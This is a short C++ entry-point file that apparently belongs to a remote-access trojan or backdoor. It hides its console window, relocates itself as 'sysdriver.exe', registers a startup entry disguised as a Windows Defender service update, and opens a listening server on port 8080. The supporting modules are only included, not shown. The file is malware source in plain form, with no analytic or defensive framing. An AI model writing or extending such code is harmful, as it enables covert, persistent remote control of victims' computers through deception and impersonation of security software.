#include "core/server.hpp"
#include "modules/hiding.hpp"

int main() {
    Hiding::HideConsole();
    if (!Hiding::CheckAndMove("SystemUpdate", "sysdriver.exe")) return 0;
    
    Hiding::InstallToStartup("WindowsDefenderServiceUpdate");
    Server server(8080);
    server.run();
    return 0;
}